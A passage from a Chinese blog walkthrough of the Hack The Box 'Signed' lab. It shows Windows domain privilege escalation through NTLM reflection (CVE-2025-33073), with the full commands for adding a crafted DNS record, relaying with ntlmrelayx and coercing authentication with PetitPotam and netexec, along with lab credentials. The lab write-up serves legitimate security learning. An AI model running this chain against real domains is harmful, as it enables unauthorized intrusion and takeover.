记得在/etc/proxychains.conf添加socks5 127.0.0.1 1080。

测试连接通过：

![image-20260926154347597](./images/10.webp)

我们要伪造的DNS:

To exploit CVE-2025-33073 via NTLM reflection, what DNS entry should the machine be coerced to? (prefixed with the machine name of Signed).

```bash
<MACHINE NAME>+1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA
dc011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA
```

接下来使用dnstools创建一个特殊的DNS记录，你可以从这里下载[dirkjanm/krbrelayx: Kerberos relaying and unconstrained delegation abuse toolkit](https://github.com/dirkjanm/krbrelayx/tree/master)

```bash
proxychains  python3 dnstool.py -u 'SIGNED.HTB\mssqlsvc' -p 'purPLE9795!@' -a add -r dc011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA -d 10.10.17.81 10.129.242.173
```

![image-20260926164704581](./images/11.webp)

开启监听：

```bash
impacket-ntlmrelayx -t 10.129.242.173 -smb2support
```

强制目标按照 **DNS记录** 发起 NTLM 认证:

```bash
proxychains python3 PetitPotam.py -d SIGNED.HTB -u 'mssqlsvc' -p 'purPLE9795!@' dc011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA 10.129.242.173
```

![image-20260926201124831](./images/12.webp)

监听winrms:

![image-20260926201207161](./images/13.webp)

通过smb来认证winrms：

```bash
proxychains -q nxc smb dc01.signed.htb -u mssqlsvc -p 'purPLE9795!@' -M
coerce_plus -o L=dc011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA M=Petit
```

![image-20260926201245532](./images/14.webp)

成功认证监听到winrms:

![image-20260926201319672](./images/15.webp)

已经转发到本地，nc监听本地：

![image-20260926201349760](./images/16.webp)

成功提权

![image-20260926202457680](./images/17.webp)

## 总结

![image-20260926203440830](./images/18.webp)

本次靶机涉及nmap的使用，mssql的使用，白银票据的伪造，proxychain代理设置，chisel代理设置。impacket套件的使用，certutil.exe是windows当中很内置的下载工具。netexec的使用，通过smb开启DNS强制认证然后将登录凭据强制转发到winrms是CVE的利用思路。

也是最近调休，不连着放假，时间断断续续的，但是万事万物难在坚持！！！

[HTB Signed](https://grrchmy.cn/2026/09/26/htb-signed/)
<https://grrchmy.cn/2026/09/26/htb-signed/>

作者
:   清屿

发布于
:   2026年9月26日

更新于
:   2026年12月11日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#HTB](https://grrchmy.cn/tag/htb/)
